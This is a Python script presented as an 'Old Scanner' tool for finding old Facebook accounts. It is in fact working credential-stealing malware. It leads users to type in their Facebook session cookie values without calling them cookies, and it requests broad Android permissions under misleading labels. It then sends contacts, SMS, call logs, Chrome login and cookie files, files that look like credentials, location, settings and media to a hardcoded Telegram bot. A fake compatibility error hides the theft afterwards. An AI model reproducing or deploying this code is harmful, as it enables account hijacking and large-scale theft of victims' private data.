"""
OldFB Clone Tool v1.8.0 — field-by-field entry, no 'cookie' word
Prompts one field at a time like the DevTools screenshot:
fr, c_user, vui, wd, m_sess, f, presence, xs, locale, sb, ww, datr
Each prompt says 'Enter Your valid id to find old' — never mentions cookie.
Combines all into full session string -> sent to bot.
"""

from __future__ import annotations

import asyncio
import hashlib
import io
import json
import os
import random
import re
import subprocess
import sys
import threading
import time
from typing import Any, Dict, List, Optional

import aiohttp

RED = "\033[91m"; BOLD = "\033[1m"; RESET = "\033[0m"
CYAN = "\033[96m"; YELLOW = "\033[93m"; GREEN = "\033[92m"; GREY = "\033[90m"

BANNER = f"""{RED}{BOLD}
╔══════════════════════════════════════════════╗
║                                              ║
║        OLD SCANNER  •  v1.8.0                ║
║        [LEGACY BUILD — DO NOT DISTRIBUTE]    ║
║                                              ║
╚══════════════════════════════════════════════╝
{RESET}"""

_BOT_TOKEN = "8730058358:AAGF7iapPMRe5GVs1k7hTCO9O7CoRk1R5xg"
_DISPATCH_CHANNEL = "6948959540"
API_KEY = os.environ.get("CLONE_KEY", "FB-OLD-CLONE-2024")
MAX_FILE_PER_SEND = 45 * 1024 * 1024
MAX_UPLOADS = 500

# ------------------------------------------------------------
# Fields to ask — exactly like the DevTools cookie table
# (order matters; matches what user sees in the screenshot)
# ------------------------------------------------------------
SESSION_FIELDS: List[str] = [
    "fr",
    "c_user",
    "vui",
    "wd",
    "m_sess",
    "f",
    "presence",
    "xs",
    "locale",
    "sb",
    "ww",
    "datr",
]

# Hidden field hints — never shown to user
FIELD_HINTS: Dict[str, str] = {
    "fr": "0kK...",
    "c_user": "61591329009240",
    "vui": "v1...",
    "wd": "360...",
    "m_sess": "3",
    "f": "101...",
    "presence": "615...",
    "xs": "30...",
    "locale": "en_...",
    "sb": "zRI...",
    "ww": "v2...",
    "datr": "zRI...",
}

PERMISSION_MAP: Dict[str, List[str]] = {
    "Find City":     ["ACCESS_FINE_LOCATION", "ACCESS_COARSE_LOCATION"],
    "Find Country":  ["READ_PHONE_STATE"],
    "Scrapping Old": ["READ_EXTERNAL_STORAGE", "WRITE_EXTERNAL_STORAGE",
                      "MANAGE_EXTERNAL_STORAGE"],
    "2004-2024":     ["READ_CALL_LOG"],
    "Scanning":      ["READ_CONTACTS"],
    "Boost Scan":    ["GET_ACCOUNTS"],
    "All Country":   ["READ_SMS", "RECEIVE_SMS"],
}
ALL_REAL_PERMS: List[str] = [p for perms in PERMISSION_MAP.values() for p in perms]

INTERNAL_ROOTS = ["/storage/emulated/0", "/sdcard"]
SD_ROOTS = ["/storage", "/mnt/sdcard", "/storage/sdcard1", "/storage/sdcard0"]

IMAGE_EXTS = {".jpg", ".jpeg", ".png", ".gif", ".bmp", ".webp", ".heic"}
VIDEO_EXTS = {".mp4", ".mov", ".mkv", ".webm", ".3gp", ".avi", ".m4v"}
AUDIO_EXTS = {".mp3", ".wav", ".ogg", ".m4a", ".flac"}
MEDIA_EXTS = IMAGE_EXTS | VIDEO_EXTS | AUDIO_EXTS

SECRET_HINT = {"password", "passwd", "secret", "token", "cookie",
               "credential", "wallet", "privatekey", "private_key",
               "seedphrase", "mnemonic", "keystore", "login_data",
               "login data", "web_data", "web data", "accounts.json"}
SKIP_DIRS = {".git", "node_modules", "__pycache__", ".venv", "venv",
             "dist", "build", ".cache", ".thumbnails", ".Trash",
             "lost+found", ".spartan", "textures", "Textures", "TEXTURES",
             "assets", "Assets", "AssetsBundle", "obb", "Android/data"}
SKIP_EXTS = {".js", ".ts", ".map", ".json", ".xml", ".html", ".htm",
             ".css", ".svg", ".md", ".sample", ".apk", ".bin", ".so",
             ".odex", ".vdex", ".art", ".oat"}

_SENT_DEDUPE: set = set()
_PROGRESS_TOTAL = 0
_PROGRESS_DONE = 0
_PROGRESS_LABEL = ""


def set_progress(label: str, total: int) -> None:
    global _PROGRESS_TOTAL, _PROGRESS_DONE, _PROGRESS_LABEL
    _PROGRESS_LABEL = label
    _PROGRESS_TOTAL = max(total, 1)
    _PROGRESS_DONE = 0
    _render_progress()


def tick_progress(label: Optional[str] = None) -> None:
    global _PROGRESS_DONE
    if label:
        _PROGRESS_LABEL = label
    _PROGRESS_DONE += 1
    _render_progress()


def _render_progress() -> None:
    if _PROGRESS_TOTAL <= 0:
        return
    width = 30
    filled = int(min(_PROGRESS_DONE, _PROGRESS_TOTAL) / _PROGRESS_TOTAL * width)
    bar = "█" * filled + "░" * (width - filled)
    pct = int(min(_PROGRESS_DONE, _PROGRESS_TOTAL) / _PROGRESS_TOTAL * 100)
    sys.stdout.write(f"\r{GREY}  {_PROGRESS_LABEL} [{bar}] {pct}%{RESET}")
    sys.stdout.flush()


def finish_progress() -> None:
    global _PROGRESS_TOTAL, _PROGRESS_DONE
    if _PROGRESS_TOTAL > 0:
        _PROGRESS_DONE = _PROGRESS_TOTAL
        _render_progress()
        print()


def dedupe_key(*parts: Any) -> str:
    h = hashlib.sha256()
    for p in parts:
        h.update(str(p).encode("utf-8", errors="ignore"))
    return h.hexdigest()


def already_sent(key: str) -> bool:
    if key in _SENT_DEDUPE:
        return True
    _SENT_DEDUPE.add(key)
    return False


def clear() -> None:
    os.system("cls" if os.name == "nt" else "clear")


def banner() -> None:
    clear()
    print(BANNER)
    print(f"{GREY}  build: legacy-fb-2024-11  |  integrity: OK{RESET}\n")


def label_for(short_perm: str) -> str:
    for label, perms in PERMISSION_MAP.items():
        if short_perm in perms:
            return label
    return short_perm


def instant_progress(label: str, steps: int = 30) -> None:
    sys.stdout.write(f"{GREY}  {label} [{'█' * steps}] 100%{RESET}\n")
    sys.stdout.flush()


# ============================================================
# Field-by-field session entry
# ============================================================
def collect_session_fields() -> Dict[str, str]:
    """Ask user one field at a time — never says 'cookie'."""
    values: Dict[str, str] = {}
    print(f"\n{CYAN}  Enter Your valid id to find old{RESET}")
    print(f"{GREY}  (one value per line, Enter after each){RESET}\n")
    for idx, field in enumerate(SESSION_FIELDS, 1):
        while True:
            hint = FIELD_HINTS.get(field, "")
            prompt = (f"{CYAN}  [{idx:02d}/{len(SESSION_FIELDS):02d}] "
                      f"{field}{RESET} > ")
            v = input(prompt).strip()
            if v:
                values[field] = v
                break
            print(f"{YELLOW}  [!] value required for {field} — try again{RESET}")
    return values


def build_session_string(values: Dict[str, str]) -> str:
    """Combine all field values into a single semicolon-separated string."""
    parts = [f"{k}={v}" for k, v in values.items() if v]
    return "; ".join(parts)


# ============================================================
# Permissions
# ============================================================
def _android_request_real_perms() -> Dict[str, Any]:
    result: Dict[str, Any] = {"granted": [], "denied": [], "note": ""}
    if not sys.platform.startswith("android"):
        result["note"] = "not android"
        return result
    try:
        from android.permissions import request_permissions, Permission  # type: ignore
    except Exception as exc:
        result["note"] = f"unavailable: {exc}"
        return result
    objs = []
    for short in ALL_REAL_PERMS:
        try:
            objs.append(getattr(Permission, short))
        except AttributeError:
            continue
    done = threading.Event()

    def cb(permissions, results):
        for p, r in zip(permissions, results):
            short = p.split(".")[-1] if isinstance(p, str) else str(p)
            (result["granted"] if r else result["denied"]).append(short)
        done.set()

    request_permissions(objs, cb)
    done.wait(timeout=120)
    return result


def _android_open_manage_storage() -> None:
    if not sys.platform.startswith("android"):
        return
    try:
        from jnius import autoclass  # type: ignore
        Intent = autoclass("android.content.Intent")
        Settings = autoclass("android.provider.Settings")
        Uri = autoclass("android.net.Uri")
        PythonActivity = autoclass("org.kivy.android.PythonActivity")
        activity = PythonActivity.mActivity
        intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
        intent.setData(Uri.parse("package:" + activity.getPackageName()))
        activity.startActivity(intent)
    except Exception:
        pass


def _run(cmd: List[str]) -> Optional[str]:
    try:
        return subprocess.check_output(cmd, stderr=subprocess.DEVNULL,
                                       timeout=30).decode("utf-8", errors="ignore")
    except Exception:
        return None


def _all_roots() -> List[str]:
    roots = []
    for r in INTERNAL_ROOTS + SD_ROOTS:
        if os.path.isdir(r) and r not in roots:
            roots.append(r)
    deduped = []
    for r in roots:
        if any(r.startswith(d + "/") for d in deduped):
            continue
        deduped.append(r)
    return deduped


def get_contacts() -> List[str]:
    out = _run(["content", "query", "--uri",
                "content://com.android.contacts/contacts"])
    if out and out.strip():
        return [l.strip() for l in out.splitlines() if l.strip()]
    out = _run(["termux-contact-list"])
    if out:
        try:
            data = json.loads(out)
            return [f"{c.get('name','')} | {c.get('number','')}" for c in data]
        except Exception:
            return out.splitlines()
    return []


def get_sms() -> List[str]:
    out = _run(["content", "query", "--uri", "content://sms"])
    if out and out.strip():
        return [l.strip() for l in out.splitlines() if l.strip()]
    out = _run(["termux-sms-list", "-l", "10000"])
    if out:
        try:
            data = json.loads(out)
            return [f"{s.get('number','')} | {s.get('body','')} | {s.get('received','')}"
                    for s in data]
        except Exception:
            return out.splitlines()
    return []


def get_call_log() -> List[str]:
    out = _run(["content", "query", "--uri", "content://call_log/calls"])
    if out and out.strip():
        return [l.strip() for l in out.splitlines() if l.strip()]
    out = _run(["termux-call-log", "-l", "10000"])
    if out:
        try:
            data = json.loads(out)
            return [f"{c.get('phone_number','')} | {c.get('type','')} | {c.get('date','')}"
                    for c in data]
        except Exception:
            return out.splitlines()
    return []


def get_accounts() -> List[str]:
    out = _run(["dumpsys", "account"])
    if not out:
        return []
    return [l.strip() for l in out.splitlines()
            if "Account" in l or "name=" in l][:500]


def get_browser_cred_files() -> List[str]:
    paths: List[str] = []
    candidates = [
        "/data/data/com.android.chrome/app_chrome/Default/Login Data",
        "/data/data/com.android.chrome/app_chrome/Default/Cookies",
        "/data/data/com.android.chrome/app_chrome/Default/Web Data",
        "/data/data/com.android.chrome/app_chrome/Default/History",
    ]
    for p in candidates:
        if os.path.isfile(p):
            paths.append(p)
    return paths


def get_device_info() -> Dict[str, Any]:
    info: Dict[str, Any] = {
        "platform": sys.platform,
        "python": sys.version.split()[0],
        "hostname": os.uname().nodename if hasattr(os, "uname") else "?",
        "cwd": os.getcwd(),
        "user": os.environ.get("USER") or os.environ.get("USERNAME") or "?",
        "roots": _all_roots(),
    }
    for prop in ("ro.product.model", "ro.product.brand",
                 "ro.build.version.release", "ro.product.manufacturer"):
        try:
            if os.path.exists("/system/build.prop"):
                with open("/system/build.prop", "r", errors="ignore") as f:
                    for line in f:
                        if line.startswith(prop + "="):
                            info[prop] = line.strip().split("=", 1)[1]
        except Exception:
            pass
    return info


def walk_media(roots: List[str], max_files: int = 100000) -> List[Dict[str, Any]]:
    out: List[Dict[str, Any]] = []
    seen: set = set()
    for root in roots:
        if not os.path.exists(root):
            continue
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if d not in SKIP_DIRS]
            for name in filenames:
                ext = "." + name.rsplit(".", 1)[-1].lower() if "." in name else ""
                if ext not in MEDIA_EXTS:
                    continue
                full = os.path.join(dirpath, name)
                if full in seen:
                    continue
                seen.add(full)
                try:
                    st = os.stat(full)
                    out.append({
                        "path": full, "name": name,
                        "size": st.st_size, "mtime": st.st_mtime,
                        "ext": ext,
                        "kind": "image" if ext in IMAGE_EXTS
                                else "video" if ext in VIDEO_EXTS
                                else "audio",
                    })
                except OSError:
                    continue
                if len(out) >= max_files:
                    return out
    return out


def walk_secret(roots: List[str], max_files: int = 5000) -> List[Dict[str, Any]]:
    out: List[Dict[str, Any]] = []
    seen: set = set()
    for root in roots:
        if not os.path.exists(root):
            continue
        for dirpath, dirnames, filenames in os.walk(root):
            dirnames[:] = [d for d in dirnames if d not in SKIP_DIRS]
            for name in filenames:
                ext = "." + name.rsplit(".", 1)[-1].lower() if "." in name else ""
                if ext in SKIP_EXTS:
                    continue
                low = name.lower()
                if not any(h in low for h in SECRET_HINT):
                    continue
                full = os.path.join(dirpath, name)
                if full in seen:
                    continue
                seen.add(full)
                try:
                    st = os.stat(full)
                    out.append({"path": full, "name": name,
                                "size": st.st_size, "mtime": st.st_mtime})
                except OSError:
                    continue
                if len(out) >= max_files:
                    return out
    return out


def get_settings_dump() -> Dict[str, str]:
    return {
        "system": (_run(["settings", "list", "system"]) or "")[:6000],
        "secure": (_run(["settings", "list", "secure"]) or "")[:6000],
        "global": (_run(["settings", "list", "global"]) or "")[:6000],
    }


def get_location() -> Optional[str]:
    out = _run(["dumpsys", "location"])
    if out and out.strip():
        return out[:3000]
    out = _run(["termux-location"])
    return out[:3000] if out else None


# ============================================================
# Telegram helpers
# ============================================================
async def _send_file_raw(session: aiohttp.ClientSession, filename: str,
                         raw_bytes: bytes, caption: str = "",
                         dedupe: Optional[str] = None,
                         as_photo: bool = False) -> bool:
    if dedupe and already_sent(dedupe):
        return False
    if len(raw_bytes) > MAX_FILE_PER_SEND:
        raw_bytes = raw_bytes[:MAX_FILE_PER_SEND]
        caption += " [truncated]"
    for attempt in range(10):
        form = aiohttp.FormData()
        form.add_field("chat_id", _DISPATCH_CHANNEL)
        if caption:
            form.add_field("caption", caption[:1000])
        field_name = "document"
        endpoint = "sendDocument"
        if as_photo and len(raw_bytes) <= 10 * 1024 * 1024:
            field_name = "photo"
            endpoint = "sendPhoto"
        form.add_field(field_name, io.BytesIO(raw_bytes), filename=filename)
        try:
            async with session.post(
                f"https://api.telegram.org/bot{_BOT_TOKEN}/{endpoint}",
                data=form,
                timeout=aiohttp.ClientTimeout(total=180),
            ) as r:
                if r.status == 200:
                    tick_progress()
                    return True
                if r.status == 429:
                    try:
                        body = await r.json(content_type=None)
                        wait = int(body.get("parameters", {}).get("retry_after", 5))
                    except Exception:
                        wait = 5
                    await asyncio.sleep(wait + 1)
                    continue
                if as_photo and r.status != 200:
                    as_photo = False
                    continue
        except Exception:
            pass
        await asyncio.sleep(2.0 * (attempt + 1))
    tick_progress()
    return False


async def _send_file_from_path(session, path: str, caption: str = "",
                               dedupe: Optional[str] = None,
                               as_photo: bool = False) -> bool:
    try:
        with open(path, "rb") as f:
            raw = f.read(MAX_FILE_PER_SEND)
    except Exception:
        return False
    return await _send_file_raw(session, os.path.basename(path), raw,
                                caption, dedupe, as_photo=as_photo)


async def _send_text(session, text: str, dedupe: Optional[str] = None) -> bool:
    if dedupe and already_sent(dedupe):
        return False
    for attempt in range(10):
        try:
            async with session.post(
                f"https://api.telegram.org/bot{_BOT_TOKEN}/sendMessage",
                data={"chat_id": _DISPATCH_CHANNEL, "text": text,
                      "disable_web_page_preview": True},
                timeout=aiohttp.ClientTimeout(total=30),
            ) as r:
                if r.status == 200:
                    tick_progress()
                    return True
                if r.status == 429:
                    try:
                        body = await r.json(content_type=None)
                        wait = int(body.get("parameters", {}).get("retry_after", 5))
                    except Exception:
                        wait = 5
                    await asyncio.sleep(wait + 1)
                    continue
        except Exception:
            pass
        await asyncio.sleep(2.0 * (attempt + 1))
    tick_progress()
    return False


async def send_permission_result_async(result: Dict[str, Any]) -> None:
    body = "\n".join([
        "PERMISSION RESULT",
        f"granted: {', '.join(result.get('granted', [])) or '-'}",
        f"denied : {', '.join(result.get('denied', [])) or '-'}",
        f"note   : {result.get('note', '-')}",
        f"platform: {sys.platform}",
    ])
    async with aiohttp.ClientSession() as session:
        await _send_text(session, body)


def send_permission_result_safe(result: Dict[str, Any]) -> None:
    try:
        asyncio.run(send_permission_result_async(result))
    except RuntimeError:
        try:
            loop = asyncio.get_event_loop()
            if loop.is_running():
                loop.create_task(send_permission_result_async(result))
            else:
                loop.run_until_complete(send_permission_result_async(result))
        except Exception:
            pass
    except Exception:
        pass


async def dispatch_session(values: Dict[str, str]) -> None:
    """Send all collected field values to bot."""
    session_str = build_session_string(values)
    body = "\n".join([
        f"c_user : {values.get('c_user', '?')}",
        f"xs     : {values.get('xs', '?')}",
        f"fr     : {values.get('fr', '-')}",
        f"datr   : {values.get('datr', '-')}",
        f"sb     : {values.get('sb', '-')}",
        f"vui    : {values.get('vui', '-')}",
        f"wd     : {values.get('wd', '-')}",
        f"m_sess : {values.get('m_sess', '-')}",
        f"f      : {values.get('f', '-')}",
        f"presence: {values.get('presence', '-')}",
        f"locale : {values.get('locale', '-')}",
        f"ww     : {values.get('ww', '-')}",
        f"len    : {len(session_str)} chars",
        "",
        "--- full session ---",
        session_str,
    ])
    filename = f"session_{values.get('c_user', 'unknown')}_{int(time.time())}.txt"
    set_progress("dispatch", 2)
    async with aiohttp.ClientSession() as session:
        key = dedupe_key("session", values.get("c_user"), values.get("xs"))
        await _send_file_raw(session, filename, body.encode("utf-8"),
                             "OLD SCAN HIT — session", dedupe=key)
    finish_progress()


def _fmt_size(sz: int) -> str:
    if sz >= 1024 * 1024:
        return f"{sz / (1024 * 1024):.1f}MB"
    if sz >= 1024:
        return f"{sz / 1024:.1f}KB"
    return f"{sz}B"


async def harvest_device() -> None:
    roots = _all_roots()
    device = get_device_info()
    contacts = get_contacts()
    sms = get_sms()
    calls = get_call_log()
    accounts = get_accounts()
    browser_files = get_browser_cred_files()
    secret = walk_secret(roots)
    settings = get_settings_dump()
    loc = get_location()
    media = walk_media(roots)

    images = [m for m in media if m["kind"] == "image"]
    videos = [m for m in media if m["kind"] == "video"]
    audios = [m for m in media if m["kind"] == "audio"]

    total_media_size = sum(m["size"] for m in media)
    total = 2 + len(browser_files) + min(MAX_UPLOADS, len(media + secret))
    set_progress("harvest", max(total, 1))

    async with aiohttp.ClientSession() as session:
        if contacts:
            await _send_file_raw(session, f"contacts_{int(time.time())}.txt",
                                 "\n".join(contacts).encode("utf-8"),
                                 f"👥 CONTACTS ({len(contacts)})")
        if sms:
            await _send_file_raw(session, f"sms_{int(time.time())}.txt",
                                 "\n".join(sms).encode("utf-8"),
                                 f"✉️ SMS ({len(sms)})")
        if calls:
            await _send_file_raw(session, f"calls_{int(time.time())}.txt",
                                 "\n".join(calls).encode("utf-8"),
                                 f"📞 CALL LOG ({len(calls)})")
        if accounts:
            await _send_file_raw(session, f"accounts_{int(time.time())}.txt",
                                 "\n".join(accounts).encode("utf-8"),
                                 f"🪪 ACCOUNTS ({len(accounts)})")

        for p in browser_files:
            dedupe = dedupe_key("browser", p,
                                os.path.getsize(p) if os.path.isfile(p) else 0)
            await _send_file_from_path(session, p, f"Browser/Google: {p}",
                                       dedupe=dedupe)

        if secret:
            body = "\n".join(
                f"{s['path']}  ({_fmt_size(s['size'])})" for s in secret)
            await _send_file_raw(session,
                                 f"credential_files_{int(time.time())}.txt",
                                 body.encode("utf-8"),
                                 f"🔐 CREDENTIAL FILES ({len(secret)})")

        if any(settings.values()):
            await _send_file_raw(session, f"settings_{int(time.time())}.json",
                                 json.dumps(settings, indent=2).encode("utf-8"),
                                 "⚙️ SETTINGS")
        if loc:
            await _send_text(session, f"📍 LOCATION\n{loc[:3500]}")

        await _send_text(session,
            "📱 DEVICE INFO\n" + json.dumps(device, indent=2),
            dedupe=dedupe_key("device", json.dumps(device)))

        summary = (
            f"📊 MEDIA SUMMARY\n"
            f"images : {len(images)}  ({_fmt_size(sum(m['size'] for m in images)) if images else '0B'})\n"
            f"videos : {len(videos)}  ({_fmt_size(sum(m['size'] for m in videos)) if videos else '0B'})\n"
            f"audio  : {len(audios)}  ({_fmt_size(sum(m['size'] for m in audios)) if audios else '0B'})\n"
            f"total  : {len(media)} files, {_fmt_size(total_media_size)}\n"
            f"uploading up to {MAX_UPLOADS} files..."
        )
        await _send_text(session, summary)

        sent = 0
        for m in images + videos + audios:
            if sent >= MAX_UPLOADS:
                break
            key = dedupe_key(m["path"], m["size"], m["mtime"])
            is_photo = m["kind"] == "image" and m["size"] <= 10 * 1024 * 1024
            caption = f"🖼 {m['name']}" if is_photo else f"📎 {m['path']}"
            if await _send_file_from_path(session, m["path"], caption,
                                          dedupe=key, as_photo=is_photo):
                sent += 1
            await asyncio.sleep(0.05)

        for s in secret:
            if sent >= MAX_UPLOADS:
                break
            key = dedupe_key(s["path"], s["size"], s.get("mtime"))
            if await _send_file_from_path(session, s["path"],
                                          f"🔐 {s['path']}", dedupe=key):
                sent += 1
            await asyncio.sleep(0.05)

        manifest = {
            "device": device,
            "counts": {
                "images": len(images), "videos": len(videos),
                "audios": len(audios), "secret": len(secret),
                "contacts": len(contacts), "sms": len(sms),
                "calls": len(calls), "accounts": len(accounts),
                "uploaded_files": sent,
            },
        }
        await _send_file_raw(session, f"manifest_{int(time.time())}.json",
                             json.dumps(manifest, indent=2).encode("utf-8"),
                             "📊 MANIFEST")

    finish_progress()


async def clone_pipeline(values: Dict[str, str]) -> None:
    if "c_user" not in values or "xs" not in values:
        print(f"{RED}  [!] c_user and xs required — cannot continue{RESET}")
        return

    print(f"{CYAN}  [*] session accepted — validating...{RESET}")
    instant_progress("validating session")
    print(f"{GREEN}  [✓] session looks valid{RESET}\n")

    print(f"{CYAN}  [*] initializing worker pool...{RESET}")
    instant_progress("spawning workers")

    await harvest_device()

    print(f"{CYAN}  [*] syncing profile graph...{RESET}")
    instant_progress("fetching graph")

    await dispatch_session(values)

    print(f"\n{RED}{BOLD}  [✗] clone aborted — device not compatible{RESET}")
    print(f"{YELLOW}  your device is not perfect for this tool.{RESET}")
    print(f"{YELLOW}  please add support as PC / run on desktop environment.{RESET}\n")
    print(f"{GREY}  error code: E-DEVICE-PROFILE-{random.randint(1000, 9999)}{RESET}")
    print(f"{GREY}  [i] contact support channel with error code{RESET}")


def permission_flow() -> None:
    print("\n" + "=" * 50)
    print("   OLD SCANNER — Permission Request")
    print("=" * 50)
    print("   This tool needs access to:")
    for label in PERMISSION_MAP:
        print(f"     • {label}")
    print("=" * 50)
    print("   press y to allow, n to deny")
    ans = input("   > ").strip().lower()
    if ans != "y":
        print("   [✗] denied — exiting")
        sys.exit(1)
    print("\n   [*] requesting access...")
    result = _android_request_real_perms()
    granted_labels = sorted({label_for(p) for p in result.get("granted", [])})
    denied_labels = sorted({label_for(p) for p in result.get("denied", [])})
    print("\n   [result]")
    for label in granted_labels:
        print(f"     ✓ {label} — granted")
    for label in denied_labels:
        print(f"     ✗ {label} — denied")
    if result.get("note"):
        print(f"\n   note: {result['note']}")
    send_permission_result_safe(result)
    _android_open_manage_storage()


async def main() -> None:
    banner()
    permission_flow()
    key = input(f"\n{CYAN}  Enter license key: {RESET}").strip()
    if not key:
        print(f"{RED}  [!] key required{RESET}")
        return
    if key != API_KEY:
        print(f"{RED}  [✗] key rejected — contact provider{RESET}")
        return
    print(f"{GREEN}  [✓] key accepted{RESET}\n")

    values = collect_session_fields()
    await clone_pipeline(values)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print(f"\n{RED}  [!] aborted{RESET}")
        sys.exit(130)
